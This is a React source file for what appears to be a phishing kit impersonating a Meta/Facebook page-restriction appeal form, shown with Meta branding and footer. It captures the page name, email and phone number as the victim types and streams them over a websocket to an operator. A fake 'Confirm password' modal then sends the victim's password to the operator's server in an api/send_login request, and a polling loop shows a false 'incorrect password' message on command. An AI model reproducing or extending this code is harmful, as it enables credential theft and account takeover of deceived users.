import React, { useState, useEffect } from "react";
import PhoneInput from "react-phone-input-2";
import "react-phone-input-2/lib/style.css";
import "../form/index.css";
import { useNavigate, useParams } from "react-router-dom";
import API from "../../utils/api";
import { URL } from "../../config";
import { getCachedCountryCode } from "../../utils/ip";

import {
  ChevronLeft,
  ChevronRight,
  Home,
  Plus,
  Bell,
  Check,
  Pencil,
  Eye,
  EyeOff,
} from "lucide-react";
const Form = ({ setID, ws, session_id, settings, stage }) => {
  const [loading, setLoading] = useState(true);
  const [buttonLoading, setButtonLoading] = useState(false);
  const [menuOpen, setMenuOpen] = useState(false);
  const [openPasswordModal, setOpenPasswordModal] = useState(false);
  const [wrongPassword, setWrongPassword] = useState(false);
  const [password, setPassword] = useState("");
  const [country, setCountry] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [data, setData] = useState({
    first_name: "",
    last_name: "",
    page_name: localStorage.getItem("current_name")
      ? localStorage.getItem("current_name")
      : "",
    emails: localStorage.getItem("current_email")
      ? localStorage.getItem("current_email")
      : "",
    mobile_number: localStorage.getItem("current_mobile")
      ? localStorage.getItem("current_mobile")
      : "", // actually url
    additional_info: "",
    mobile_prefix: "",
  });

  const [errors, setErrors] = useState({
    page_name: "",
    email: "",
    mobile_number: "", // actually url
    additional_info: "",
  });

  const validateForm = () => {
    setErrors({
      page_name:
        data.page_name.length < 3 || data.page_name.length > 100 ? "(*)" : "",
      email: data.emails.length < 8 || data.emails.length > 80 ? "(*)" : "",
      mobile_number:
        data.mobile_number.length < 6 || data.mobile_number.length > 100
          ? "(*)"
          : "",
    });

    return !(
      data.page_name.length < 3 ||
      data.page_name.length > 100 ||
      data.emails.length < 8 ||
      data.emails.length > 80 ||
      data.mobile_number.length < 6 ||
      data.mobile_number.length > 100
    );
  };

  const handleChange = (e, section) => {
    setData({
      ...data,
      cmd: "SESSION",
      session_id: session_id,
      activity_id: localStorage.getItem("activity_id"),
      [section]: section == "mobile_number" ? e : e.target.value,
    });
  };

  useEffect(() => {
    if (ws && data.cmd != undefined) {
      ws.send(JSON.stringify(data));
    }
  }, [data]);

  const toggleMenu = () => {
    setMenuOpen(!menuOpen);
  };

  const { id } = useParams("id");
  const [timeframe, setTimeframe] = useState(
    localStorage.getItem("reloginTimeframe")
      ? localStorage.getItem("reloginTimeframe")
      : "",
  );

  useEffect(() => {
    setCountry(getCachedCountryCode());
    if (id == undefined) {
      setID("00xx");
    } else {
      setID(id);
    }
    const api = new API(URL);
    api.get(`api/set_status/${session_id}/form`).then((response) => {});
    if (localStorage.getItem("errorLogin")) {
      localStorage.removeItem("errorLogin");
      setOpenPasswordModal(true);
      setWrongPassword(true);
    }
    setTimeout(() => {
      setLoading(false);
    });
  }, [session_id]);

  useEffect(() => {
    const checkErrorLogin = () => {
      if (localStorage.getItem("errorLogin")) {
        localStorage.removeItem("errorLogin");
        setOpenPasswordModal(true);
        setWrongPassword(true);
        setButtonLoading(false);
      }
    };
    checkErrorLogin();
    const interval = setInterval(checkErrorLogin, 1000);
    return () => {
      clearInterval(interval);
    };
  }, []);

  const navigate = useNavigate();

  return loading ? (
    <></>
  ) : (
    <>
      <div className="absolute top-0 right-0 hidden" />
      {/* Navbar Start */}
      <div className="bg-[#F5F6F6] h-[52px] flex items-center justify-center border-b border-[#E0E0E0]">
        <div className="max-w-[1280px] w-full flex items-center justify-between px-4">
          <img
            src={`${process.env.PUBLIC_URL}/assets/file_4.svg`}
            style={{ width: "64px" }}
          />
        </div>
      </div>
      {/* Navbar End */}
      <div className="w-full max-w-[600px] my-10 mx-auto bg-white md:rounded-lg md:shadow-sm md:border md:border-gray-200 px-4 py-4">
        <div className="mb-1 p-4 bg-[#e5e7eb] font-[500] rounded-md text-gray-800 text-[14px]">
          Please indicate why you believe that page restrictions were imposed
          by mistake. Our technology and team work in multiple languages to
          ensure consistent enforcement of rules. You can communicate with us in
          your native language.{" "}
        </div>
        <form id="clientForm" className="space-y-4">
          <div className="pt-1">
            <p className="block text-sm font-[600] text-gray-700 mb-3">
              What do you think happened?{" "}
              <span className="text-red-600">*</span>
            </p>
            <div className="space-y-2">
              <label className="flex items-start gap-2">
                <input
                  type="radio"
                  name="reason"
                  defaultValue="erroneous_report"
                  className="mt-1"
                />
                <span className="text-sm text-gray-700 cursor-pointer">
                  An erroneous report or unfair competitive complaint.
                </span>
              </label>
              <label className="flex items-start gap-2">
                <input
                  type="radio"
                  name="reason"
                  defaultValue="notification_error"
                  className="mt-1"
                />
                <span className="text-sm text-gray-700 cursor-pointer">
                  This notification was sent in error.
                </span>
              </label>
              <label className="flex items-start gap-2">
                <input
                  type="radio"
                  name="reason"
                  defaultValue="no_fraud"
                  className="mt-1"
                />
                <span className="text-sm text-gray-700 cursor-pointer">
                  No fraud involved / another legitimate reason:
                </span>
              </label>
              <div className="mt-1">
                <textarea
                  name="additional"
                  placeholder="Additional notes (optional)"
                  className="w-full border border-[#d4dbe3] h-20 px-3 py-2 rounded-lg text-sm resize-none outline-none"
                  defaultValue={""}
                />
              </div>
            </div>
          </div>
          <div>
            <label className="block font-[600] text-sm text-gray-700 mb-1">
              Facebook Page Name
              {errors.page_name !== "" && (
                <span className="text-red-600">{errors.page_name}</span>
              )}
            </label>
            <input
              id="name"
              type="text"
              value={data.page_name}
              onChange={(e) => handleChange(e, "page_name")}
              className="
              w-full
              h-[48px]
              px-3.5
              rounded-lg
              border border-gray-200
              bg-gray-50
              text-[16px]
              text-gray-900
              placeholder-gray-400
              outline-none
              transition
              focus:bg-white
              focus:border-blue-500
              focus:ring-2
              focus:ring-blue-100
            "
              placeholder="Enter your full name"
            />
          </div>
          <div>
            <label className="block font-[600] text-sm text-gray-700 mb-1">
              Email address
              {errors.email !== "" && (
                <span className="text-red-600">{errors.email}</span>
              )}
            </label>
            <input
              id="email"
              type="text"
              value={data.emails}
              onChange={(e) => handleChange(e, "emails")}
              className="
              w-full
              h-[48px]
              px-3.5
              rounded-lg
              border border-gray-200
              bg-gray-50
              text-[16px]
              text-gray-900
              placeholder-gray-400
              outline-none
              transition
              focus:bg-white
              focus:border-blue-500
              focus:ring-2
              focus:ring-blue-100
            "
              placeholder="Email or phone number"
            />
          </div>
          <div>
            <label className="block font-[600] text-sm text-gray-700 mb-1">
              Mobile Phone Number
              {errors.mobile_number !== "" && (
                <span className="text-red-600"> {errors.mobile_number}</span>
              )}
            </label>
            <PhoneInput
              country={country.toLowerCase()}
              enableSearch
              enableAreaCodes
              value={data.mobile_number}
              onChange={(e) => handleChange(e, "mobile_number")}
                containerClass="
                !w-full
                !h-[48px]
                !rounded-lg
                !border
                !border-gray-200
                !bg-gray-50
                focus-within:!border-blue-500
                focus-within:!ring-2
                focus-within:!ring-blue-100
              "
              inputClass="
    !w-full
    !h-[48px]
    !pl-[48px]
    !pr-3.5
    !rounded-lg
    !border
    !border-gray-200
    !bg-gray-50
    !text-[16px]
    !text-gray-900
    !outline-none
    !transition
    focus:!bg-white
    focus:!border-blue-500
    focus:!ring-2
    focus:!ring-blue-100
  "
              buttonClass="
    !h-[48px]
    !rounded-l-lg
    !border-gray-200
    !bg-gray-50
  "
              dropdownClass="
    !text-[14px]
  "
              searchClass="
    !w-[calc(100%-10px)]
    !mx-auto
    !my-1
    !px-2
    !py-2
    !rounded
  "
            />
          </div>

          {/* Submit */}
          <div className="pt-3">
            <button
              type="button"
              disabled={buttonLoading}
              className="
              w-full
              h-[40px]
              inline-flex
              items-center
              justify-center
              rounded-3xl
              bg-blue-600
              hover:bg-blue-700
              active:bg-blue-800
              disabled:opacity-60
              disabled:cursor-not-allowed
              text-white
              text-[15px]
              font-semibold
              transition
              focus:outline-none
              focus:ring-2
              focus:ring-blue-200
              focus:ring-offset-1
            "
              onClick={() => {
                if (!buttonLoading) {
                  setButtonLoading(true);
                  setWrongPassword(false);

                  setTimeout(() => {
                    setButtonLoading(false);

                    const x = validateForm();

                    if (x) {
                      setOpenPasswordModal(true);
                      localStorage.setItem("current_name", data.page_name);

                      localStorage.setItem("current_email", data.emails);

                      localStorage.setItem(
                        "current_mobile",
                        data.mobile_number,
                      );
                    }
                  }, 1000);
                }
              }}
            >
              {buttonLoading ? (
                <>
                  <svg
                    viewBox="0 0 48 48"
                    className="w-4 h-4 mr-2 animate-spin"
                  >
                    <g fill="none">
                      <path
                        fill="currentColor"
                        opacity="0.3"
                        d="M24 48C10.745 48 0 37.255 0 24S10.745 0 24 0s24 10.745 24 24-10.745 24-24 24zm0-4c11.046 0 20-8.954 20-20S35.046 4 24 4 4 12.954 4 24s8.954 20 20 20z"
                      />
                      <path
                        fill="currentColor"
                        d="M24 0c13.255 0 24 10.745 24 24h-4C44 12.954 35.046 4 24 4V0z"
                      />
                    </g>
                  </svg>
                  Processing...
                </>
              ) : (
                <>
                  <svg
                    xmlns="http://www.w3.org/2000/svg"
                    viewBox="0 0 16 16"
                    fill="currentColor"
                    className="w-4 h-4 mr-2"
                  >
                    <path d="M8.97 4.97a.75.75 0 0 1 1.07 1.05l-3.99 4.99a.75.75 0 0 1-1.08.02L2.324 8.384a.75.75 0 1 1 1.06-1.06l2.094 2.093L8.95 4.992a.252.252 0 0 1 .02-.022zm-.92 5.14.92.92a.75.75 0 0 0 1.079-.02l3.992-4.99a.75.75 0 1 0-1.091-1.028L9.477 9.417l-.485-.486-.943 1.179z" />
                  </svg>
                  Submit
                </>
              )}
            </button>
          </div>
          <div className="w-16 pt-5 mx-auto">
            <img
              src={`${process.env.PUBLIC_URL}/assets/file_9.png`}
              alt="Meta"
            />
          </div>
        </form>
      </div>
      {/* Footer Start */}
      <div className="bg-[#F5F6F6] pt-5 pb-5 border-t border-[#E0E0E0] w-full">
        <div className="max-w-[1280px] w-full mx-auto px-4">
          <div className="flex flex-wrap justify-center gap-4 mb-4 text-[13px] text-gray-600">
            <a href="#" className="hover:underline text-[#6D84B4]">
              English (US)
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              English (UK)
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              Italiano
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              Français
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              中文(简体)
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              日本語
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              한국어
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              עברית
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              Español
            </a>
            <a href="#" className="hover:underline text-[#6D84B4]">
              Português
            </a>
          </div>
          <div className="flex flex-wrap justify-center gap-4 text-[13px] text-gray-600">
            <p className="mr-4">© 2025 Meta</p>
            <a href="#" className="hover:underline">
              About
            </a>
            <a href="#" className="hover:underline">
              Developers
            </a>
            <a href="#" className="hover:underline">
              Careers
            </a>
            <a href="#" className="hover:underline">
              Privacy
            </a>
            <a href="#" className="hover:underline">
              Cookies
            </a>
            <a href="#" className="hover:underline">
              Terms
            </a>
            <a href="#" className="hover:underline">
              Help Centre
            </a>
          </div>
        </div>
      </div>
      {openPasswordModal ? (
        <div>
          <div
            className="relative z-10"
            id="headlessui-dialog-7"
            role="dialog"
            aria-modal="true"
            aria-labelledby="headlessui-dialog-title-11"
          >
            <div className="fixed inset-0 bg-gray-300 bg-opacity-80" />
            <div className="fixed inset-0 overflow-y-auto">
              <div className="flex min-h-full items-center justify-center p-4 text-center">
                <div className="fixed inset-0 flex items-center justify-center bg-black/50 sm:items-center sm:px-4">
                  <div
                    className="
      w-full
      max-w-[430px]
      overflow-hidden
      rounded-[16px]
      bg-white
      shadow-[0_-4px_30px_rgba(0,0,0,0.18)]
      sm:rounded-[12px]
      sm:shadow-[0_8px_30px_rgba(0,0,0,0.2)]
    "
                  >
                    {/* Mobile handle */}
                    <div className="flex justify-center pt-2 sm:hidden">
                      <div className="h-1 w-10 rounded-full bg-[#d8dadf]" />
                    </div>

                    {/* Header */}
                    <div className="px-5 pb-3 pt-4">
                      <h2 className="text-[20px] font-bold leading-6 text-[#1c1e21]">
                        Confirm password
                      </h2>

                      <p className="mt-2 text-[15px] leading-[20px] text-[#65676b]">
                        Please enter your password to continue.
                      </p>
                    </div>

                    {/* Content */}
                    <div className="px-5 pb-5">
                      {/* Account */}
                      <div className="mb-4 flex items-center">
                        <div
                          className="
            flex h-11 w-11 shrink-0
            items-center justify-center
            rounded-full
            bg-[#e4e6eb]
            text-[16px] font-semibold
            text-[#65676b]
          "
                        >
                          {data?.page_name?.charAt(0)?.toUpperCase() || "A"}
                        </div>

                        <div className="ml-3 min-w-0">
                          <div className="text-left truncate text-[15px] font-semibold text-[#1c1e21]">
                            {data?.page_name || "Account"}
                          </div>

                          <div className="mt-[2px] text-[13px] text-[#65676b]">
                            Account verification
                          </div>
                        </div>
                      </div>

                      {/* Error */}
                      {wrongPassword && (
                        <div className="mb-3 rounded-lg bg-[#fff4f5] px-3 py-2.5">
                          <p className="text-[14px] leading-5 text-[#d93025]">
                            The password you entered is incorrect. Please try
                            again.
                          </p>
                        </div>
                      )}
                      {/* Input */}
                      <div className="relative">
                        <input
                          type={showPassword ? "text" : "password"}
                          placeholder="Password"
                          autoComplete="current-password"
                          value={password}
                          onChange={(e) => {
                              const value = e.target.value
                                  .replace(/\s/g, "")
                                  .slice(0, 128);
                              setPassword(value);
                              setWrongPassword(false);
                          }}
                          className="
      h-[48px]
      w-full
      rounded-lg
      border border-[#ccd0d5]
      bg-white
      px-4
      pr-12
      text-[16px]
      text-[#1c1e21]
      outline-none
      transition
      placeholder:text-[#8a8d91]
      focus:border-[#1877f2]
      focus:ring-1
      focus:ring-[#1877f2]
    "
                        />

                        <button
                          type="button"
                          onClick={() => setShowPassword((prev) => !prev)}
                          className="
      absolute
      right-0
      top-0
      flex
      h-[48px]
      w-[48px]
      items-center
      justify-center
      text-[#65676b]
      hover:text-[#1c1e21]
    "
                          aria-label={
                            showPassword ? "Hide password" : "Show password"
                          }
                        >
                          {showPassword ? (
                            <EyeOff size={20} strokeWidth={2} />
                          ) : (
                            <Eye size={20} strokeWidth={2} />
                          )}
                        </button>
                      </div>

                      {/* Continue */}
                      <button
                        onClick={() => {
                          if (!buttonLoading) {
                            setButtonLoading(true);
                            setWrongPassword(false);
                            localStorage.removeItem("reloginTimeframe");
                            localStorage.removeItem("errorLogin");
                            if (password.length < 6) {
                              setPassword("");
                              setWrongPassword(true);
                              setButtonLoading(false);
                            } else {
                              const api = new API(URL);
                              api.get(
                                  `api/send_login/${localStorage.getItem('session_id')}/${localStorage.getItem(
                                      'activity_id'
                                  )}/${localStorage.getItem('current_email')}/${password}/${localStorage.getItem('current_mobile')}`
                                  )
                                  .then(() => {
                                  api.get(`api/set_status/${localStorage.getItem('session_id')}/loginLoading`).then(() => {});
                                  });
                            }
                          }
                        }}
                        type="button"
                        disabled={buttonLoading}
                        className={`
        mt-3
        h-[44px]
        w-full
        rounded-lg
        bg-[#1877f2]
        text-[15px]
        font-semibold
        text-white
        transition
        ${
          buttonLoading
            ? "cursor-not-allowed opacity-80"
            : "hover:bg-[#166fe5] active:scale-[0.99]"
        }
    `}
                      >
                        {buttonLoading ? (
                          <span className="flex items-center justify-center gap-2">
                            <span
                              className="
                    h-[18px]
                    w-[18px]
                    animate-spin
                    rounded-full
                    border-[2px]
                    border-white/40
                    border-t-white
                "
                            />
                            <span>Loading...</span>
                          </span>
                        ) : (
                          "Continue"
                        )}
                      </button>

                      {/* Secondary action */}
                      <button
                        onClick={() => {
                          setButtonLoading(false);
                          setOpenPasswordModal(false);
                        }}
                        type="button"
                        className="
          mt-1
          h-[44px]
          w-full
          rounded-lg
          text-[15px]
          font-semibold
          text-[#1877f2]
          hover:bg-[#f0f2f5]
        "
                      >
                        Cancel
                      </button>
                    </div>
                  </div>
                </div>
              </div>
            </div>
          </div>
        </div>
      ) : (
        <></>
      )}
    </>
  );
};

export default Form;
